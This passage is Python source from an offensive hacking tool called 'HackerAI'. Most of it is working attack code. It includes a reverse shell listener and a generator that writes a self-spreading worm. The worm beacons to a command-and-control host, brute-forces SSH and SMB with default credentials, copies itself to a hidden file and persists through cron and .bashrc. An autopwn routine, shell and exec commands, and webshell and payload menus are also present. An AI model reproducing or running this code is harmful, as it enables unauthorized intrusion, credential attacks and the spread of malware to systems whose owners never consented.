            subprocess.run(f"nc -lvnp {port}", shell=True)
        except KeyboardInterrupt:
            print("\n[-] Listener stopped")
        except:
            # Pure Python fallback listener
            self._python_listener(int(port))
    
    def _python_listener(self, port):
        """Pure Python reverse shell listener"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("0.0.0.0", port))
            s.listen(1)
            print(f"[*] Listening on 0.0.0.0:{port}")
            print("[*] Waiting for connection...")
            
            conn, addr = s.accept()
            print(f"[+] Connection from {addr}")
            
            while True:
                cmd = input(f"\033[1;32mShell@{addr[0]}>\033[0m ")
                if cmd.lower() in ["exit", "quit"]:
                    conn.send(b"exit\n")
                    break
                conn.send((cmd + "\n").encode())
                data = conn.recv(4096).decode(errors='ignore')
                print(data)
            
            conn.close()
        except KeyboardInterrupt:
            print("\n[-] Listener stopped")
        except Exception as e:
            print(f"[!] Error: {e}")
    
    # ========== WORM GENERATOR ==========
    
    def do_worm(self, arg):
        """Generate self-spreading worm: worm <target> <method>
        Methods: ssh, spread"""
        args = arg.split()
        target = args[0] if args else (self.target or "127.0.0.1")
        method = args[1] if len(args) > 1 else "ssh"
        
        worm_code = f'''#!/usr/bin/env python3
"""
HackerAI Worm - Authorized Penetration Testing Payload
"""
import os, sys, socket, subprocess, threading, time, json, random

C2_HOST = "{target}"
C2_PORT = {self.lport or 4444}

class Worm:
    def __init__(self):
        self.infected = set()
        self.running = True
    
    def beacon(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((C2_HOST, C2_PORT))
            s.send(json.dumps({{"host": socket.gethostname(),"user": os.getenv("USER")}}).encode())
            s.close()
        except: pass
    
    def spread_ssh(self, target_ip):
        """Try common credentials via SSH"""
        creds = [
            ("root","root"),("root","toor"),("root","admin"),
            ("admin","admin"),("admin","12345"),("admin","password"),
            ("user","user"),("test","test"),("pi","raspberry"),
            ("ubuntu","ubuntu"),("admin","admin123")
        ]
        for user, pwd in creds:
            try:
                result = subprocess.run(
                    f"sshpass -p '{pwd}' ssh -o StrictHostKeyChecking=no {user}@{target_ip} 'echo infected'",
                    shell=True, capture_output=True, timeout=5
                )
                if b"infected" in result.stdout:
                    # Copy itself
                    subprocess.run(
                        f"sshpass -p '{pwd}' scp -o StrictHostKeyChecking=no $0 {user}@{target_ip}:/tmp/.sysupdate",
                        shell=True, timeout=5
                    )
                    subprocess.run(
                        f"sshpass -p '{pwd}' ssh -o StrictHostKeyChecking=no {user}@{target_ip} 'chmod +x /tmp/.sysupdate && nohup /tmp/.sysupdate &'",
                        shell=True, timeout=5
                    )
                    self.infected.add(target_ip)
                    print(f"[+] Infected: {target_ip}")
                    return True
            except: pass
        return False
    
    def spread_smb(self, target_ip):
        """Try common SMB credentials"""
        creds = [
            ("administrator","admin"),("administrator","12345"),
            ("admin","admin"),("user","user"),("guest","")
        ]
        for user, pwd in creds:
            try:
                result = subprocess.run(
                    f"smbclient -L {target_ip} -U {user}%{pwd} -N 2>/dev/null",
                    shell=True, capture_output=True, timeout=5
                )
                if result.returncode == 0:
                    subprocess.run(
                        f"smbclient \\\\\\\\{target_ip}\\\\ADMIN$ -U {user}%{pwd} -c 'put /tmp/.sysupdate'",
                        shell=True, timeout=5
                    )
                    self.infected.add(target_ip)
                    return True
            except: pass
        return False
    
    def spread(self):
        """Main spreading loop"""
        while self.running:
            subnet = ".".join(C2_HOST.split(".")[:-1])
            for i in range(1, 255):
                ip = f"{{subnet}}.{{i}}"
                if ip not in self.infected and ip != C2_HOST:
                    if random.choice([True, False]):
                        self.spread_ssh(ip)
                    else:
                        self.spread_smb(ip)
            time.sleep(30)
    
    def persist(self):
        """Maintain persistence"""
        if sys.platform == "linux":
            # Cron
            cron = "*/10 * * * * python3 /tmp/.sysupdate"
            subprocess.run(f'(crontab -l 2>/dev/null; echo "{{cron}}") | crontab -', shell=True)
            # .bashrc
            with open(os.path.expanduser("~/.bashrc"), "a") as f:
                f.write("\\nalias python='python3 /tmp/.sysupdate &'\n")
        elif os.name == "nt":
            # Windows registry
            pass
    
    def start(self):
        self.beacon()
        self.persist()
        self.spread()

if __name__ == "__main__":
    w = Worm()
    w.start()
'''
        
        fname = f"worm_{target.replace('.','_')}_{int(time.time())}.py"
        with open(fname, 'w') as f:
            f.write(worm_code)
        
        print(f"[+] Worm generated: {fname}")
        print(f"    Target: {target}")
        print(f"    Method: {method}")
        print(f"    Size: {len(worm_code)} bytes")
    
    # ========== AI BRAIN COMMANDS ==========
    
    def do_mode(self, arg):
        """Switch mode or list: mode <name> | mode list"""
        if not arg or arg == "list":
            print(self.brain.list_modes())
        else:
            result = self.brain.set_mode(arg)
            print(result)
            if "[+]" in result:
                self.prompt = f"\033[1;36m[HackerAI:{arg}]\033[0m > "
    
    def do_add_mode(self, arg):
        """Add custom mode: add_mode <name>|<prompt>"""
        if "|" not in arg:
            print("[!] Usage: add_mode <mode_name>|<prompt text>")
            print("    Example: add_mode mymode|You are a crypto expert. Break all hashes.")
            return
        name, prompt = arg.split("|", 1)
        print(self.brain.add_mode(name.strip(), prompt.strip()))
    
    def do_update_mode(self, arg):
        """Update custom mode: update_mode <name>|<new prompt>"""
        if "|" not in arg:
            print("[!] Usage: update_mode <name>|<new prompt>")
            return
        name, prompt = arg.split("|", 1)
        print(self.brain.update_mode(name.strip(), prompt.strip()))
    
    def do_delete_mode(self, arg):
        """Delete custom mode: delete_mode <name>"""
        if arg:
            print(self.brain.delete_mode(arg.strip()))
        else:
            print("[!] Usage: delete_mode <mode_name>")
    
    def do_ask(self, arg):
        """Ask the AI: ask <question>"""
        if arg:
            response = self.brain.reason(arg)
            if response:
                print(f"\n\033[1;33m[AI:{self.brain.current_mode}]\033[0m {response}")
        else:
            print("[!] Usage: ask <question>")
    
    def do_ai(self, arg):
        """Alias for ask"""
        self.do_ask(arg)
    
    # ========== AUTO MODE ==========
    
    def do_autopwn(self, arg):
        """Auto penetration test: autopwn <target>"""
        target = arg or self.target
        if not target:
            print("[!] Set target first")
            return
        
        print(f"\n{'='*50}")
        print(f"  AUTO-PWN - Target: {target}")
        print(f"{'='*50}\n")
        
        # Phase 1: Ping + DNS
        print("[Phase 1/4] Target Verification")
        self.do_ping(target)
        self.do_dns(target)
        
        # Phase 2: Port Scan
        print("\n[Phase 2/4] Port Scanning")
        open_ports = self.scanner.port_scan(target, "1-10000")
        
        # Phase 3: Service Detection
        if open_ports:
            print("\n[Phase 3/4] Service Enumeration")
            for port in open_ports[:20]:  # Limit to 20 ports
                service, banner = self.scanner.service_detect(target, port)
                print(f"  Port {port}: {service}")
            
            # Phase 4: Basic Attacks
            print("\n[Phase 4/4] Basic Exploitation")
            if 21 in open_ports:
                print("  [*] FTP port open -> Attempting brute force...")
                self.bruteforce.ftp_brute(target)
            
            if 80 in open_ports or 8080 in open_ports:
                port = 80 if 80 in open_ports else 8080
                print("  [*] Web server found -> Directory brute force...")
                self.web.dir_buster(f"http://{target}:{port}")
        
        print(f"\n{'='*50}")
        print("  AUTO-PWN Complete!")
        print(f"{'='*50}")
    
    # ========== SYSTEM COMMANDS ==========
    
    def do_shell(self, arg):
        """Run system command: shell <command>"""
        if not arg:
            print("[!] Usage: shell <command>")
            return
        try:
            result = subprocess.run(arg, shell=True, capture_output=True, text=True, timeout=30)
            out = result.stdout + result.stderr
            print(out if out else "[+] Command executed (no output)")
        except subprocess.TimeoutExpired:
            print("[!] Command timed out")
        except Exception as e:
            print(f"[!] Error: {e}")
    
    def do_python(self, arg):
        """Run Python code: python <code>"""
        if not arg:
            print("[!] Usage: python <code>")
            return
        try:
            exec(arg)
        except Exception as e:
            print(f"[!] Error: {e}")
    
    def do_install(self, arg):
        """Install tools: install <tool>"""
        if not arg:
            print("[!] Usage: install <tool_name>")
            print("    Available: nmap, hydra, python, git, curl, wget")
            return
        
        tool = arg.strip()
        if IS_TERMUX:
            print(f"[*] Installing {tool}...")
            subprocess.run(f"pkg install {tool} -y", shell=True)
        else:
            print(f"[*] Run: apt install {tool}")
    
    # ========== INFO & UTILITY ==========
    
    def do_show(self, arg):
        """Show information: show <target|config|modes|results>"""
        if arg == "target":
            print(f"  Target: {self.target or 'Not set'}")
            print(f"  LHOST:  {self.lhost or 'Not set'}")
            print(f"  LPORT:  {self.lport or 'Not set'}")
        elif arg == "config":
            print(json.dumps(self.config, indent=2, default=str))
        elif arg == "modes":
            print(self.brain.list_modes())
        elif arg == "results":
            files = list(RESULTS_DIR.glob("*.json"))
            if files:
                print(f"[*] Saved results ({len(files)}):")
                for f in sorted(files, reverse=True)[:10]:
                    print(f"  {f.name} ({f.stat().st_size} bytes)")
            else:
                print("[*] No saved results")
        else:
            print("Usage: show <target|config|modes|results>")
    
    def do_list(self, arg):
        """List available modules: list <exploits|modes|payloads>"""
        if arg == "exploits":
            print("\nAvailable Exploits:")
            print("  ftp_brute  - FTP brute force attack")
            print("  ssh_brute  - SSH brute force attack")
            print("  sqli       - SQL injection scanner")
            print("  xss        - Cross-site scripting scanner")
            print("  dirbust    - Directory/file bruteforce")
        elif arg == "modes":
            print(self.brain.list_modes())
        elif arg == "payloads":
            print("\nAvailable Payload Languages:")
            for lang in ["python", "bash", "perl", "php", "ruby", "nc", "ncat"]:
                print(f"  {lang}")
            print("\nWebshell formats:")
            for lang in ["php", "asp", "aspx", "jsp"]:
                print(f"  {lang}")
        else:
            print("Usage: list <exploits|modes|payloads>")
    
    def do_save(self, arg):
        """Save current state"""
        state = {
            "target": self.target,
            "lhost": self.lhost,
            "lport": self.lport,
            "mode": self.brain.current_mode,
            "timestamp": datetime.now().isoformat()
        }
        with open(STATE_FILE, 'w') as f:
            json.dump(state, f, indent=2)
        Config.save(self.config)
        print("[+] State saved")
    
    def do_load(self, arg):
        """Load saved state"""
        if STATE_FILE.exists():
            with open(STATE_FILE) as f:
                state = json.load(f)
            self.target = state.get("target", "")
            self.lhost = state.get("lhost", "")
            self.lport = state.get("lport", "")
            self.brain.set_mode(state.get("mode", "default"))
            self.prompt = f"\033[1;36m[HackerAI:{state.get('mode', 'default')}]\033[0m > "
            print(f"[+] State loaded (target: {self.target}, mode: {state.get('mode', 'default')})")
        else:
            print("[!] No saved state found")
    
    def do_clear(self, arg):
        """Clear screen"""
        self._clear_screen()
    
    def do_exit(self, arg):
        """Exit HackerAI"""
        self.do_save("")
        print("\n[-] Shutting down HackerAI...")
        return True
    
    def do_quit(self, arg):
        """Exit HackerAI"""
        return self.do_exit(arg)
    
    def do_EOF(self, arg):
        """Exit on Ctrl+D"""
        print()
        return self.do_exit(arg)
    
    # ========== HELP OVERRIDE ==========
    
    def do_help(self, arg):
        """Show help"""
        if arg:
            super().do_help(arg)
        else:
            c = self.config["theme"]
            r = "\033[0m"
            
            help_text = f"""
{c['primary']}╔══════════════════════════════════════════════════════════════╗
║{c['secondary']}                    COMPLETE HELP MENU                     {c['primary']}║
╚══════════════════════════════════════════════════════════════╝{r}

{c['warning']}🎯 TARGET SETUP:{r}
  target <IP>       Set target IP/hostname
  lhost <IP>        Set local IP for payloads
  lport <port>      Set local port

{c['warning']}🔍 RECONNAISSANCE:{r}
  scan <IP> <p>     Port scan (default: 1-1024)
  scan_full <IP>    Full scan with service detection
  quick <IP>        Quick scan (common ports only)
  ping <IP>         Check if target is alive
  dns <domain>      DNS resolution

{c['warning']}💥 EXPLOITATION:{r}
  exploit <type>    Run exploit (ftp_brute, sqli, xss, dirbust)
  sqli <url>        SQL injection test
  xss <url>         XSS test
  dirbust <url>     Directory bruteforce

{c['warning']}📦 PAYLOADS:{r}
  payload <l> <h> <p>  Generate reverse shell
  bind <port> <lang>   Generate bind shell
  webshell <lang>      Generate webshell (php/asp/jsp)
  listener <port>      Start reverse shell listener

{c['warning']}🧠 AI BRAIN:{r}
  mode <name>       Switch AI mode
  mode list         Show all modes
  add_mode <n>|<p>  Add custom mode
  update_mode <n>|<p> Update existing mode
  delete_mode <n>   Delete custom mode
  ask <question>    Ask the AI

{c['warning']}🤖 AUTO:{r}
  autopwn <target>  Autonomous penetration test
  worm <t> <m>      Generate worm (ssh/smb)

{c['warning']}⚙ SYSTEM:{r}
  shell <cmd>       Run system command
  python <code>     Execute Python code
  install <tool>    Install tools (nmap, hydra, etc.)
  
{c['warning']}📊 INFO:{r}
  show <target|config|modes|results>
  list <exploits|modes|payloads>
  save              Save current state
  load              Load saved state
  clear             Clear screen
  exit/quit         Exit HackerAI
"""
            print(help_text)


# ============================================================
# AUTO-SETUP SCRIPT
# ============================================================

def auto_setup():
    """Auto-setup for Termux"""
    if not IS_TERMUX:
        return
    
    print("[*] HackerAI Termux Auto-Setup...")
    
    # Update packages
    subprocess.run("pkg update -y", shell=True, capture_output=True)
    
    # Install essential tools
    tools = ["python", "clang", "git", "curl", "wget", "nmap", "hydra", "openssh"]
    for tool in tools:
        if subprocess.run(f"which {tool}", shell=True, capture_output=True).returncode != 0:
            print(f"[*] Installing {tool}...")
            subprocess.run(f"pkg install {tool} -y", shell=True, capture_output=True)
    
    # Install Python packages
    packages = ["readline", "urllib3"]
    for pkg in packages:
        try:
            __import__(pkg.replace("-", "_"))
        except:
            print(f"[*] Installing Python package: {pkg}")
            subprocess.run(f"pip install {pkg}", shell=True, capture_output=True)
    
    # Create wordlist directory
    wordlist_dir = Path("/data/data/com.termux/files/usr/share/wordlists")
    wordlist_dir.mkdir(exist_ok=True)
    
    print("[+] Auto-setup complete!")


# ============================================================
# INSTALL & RUN SCRIPT
# ============================================================

def install_script():
    """Generate install script for Termux users"""
    install_code = '''#!/data/data/com.termux/files/usr/bin/bash
# HackerAI - Termux Installer
echo "[*] Updating Termux..."
pkg update -y
echo "[*] Installing Python and tools..."
pkg install python clang git curl wget nmap hydra openssh -y
echo "[*] Downloading HackerAI..."
curl -fsSL https://raw.githubusercontent.com/hackerai/main/hackerai.py -o hackerai.py
chmod +x hackerai.py
echo "[+] Installation complete!"
echo "[*] Run: python hackerai.py"
'''
    
    with open("install_hackerai.sh", 'w') as f:
        f.write(install_code)
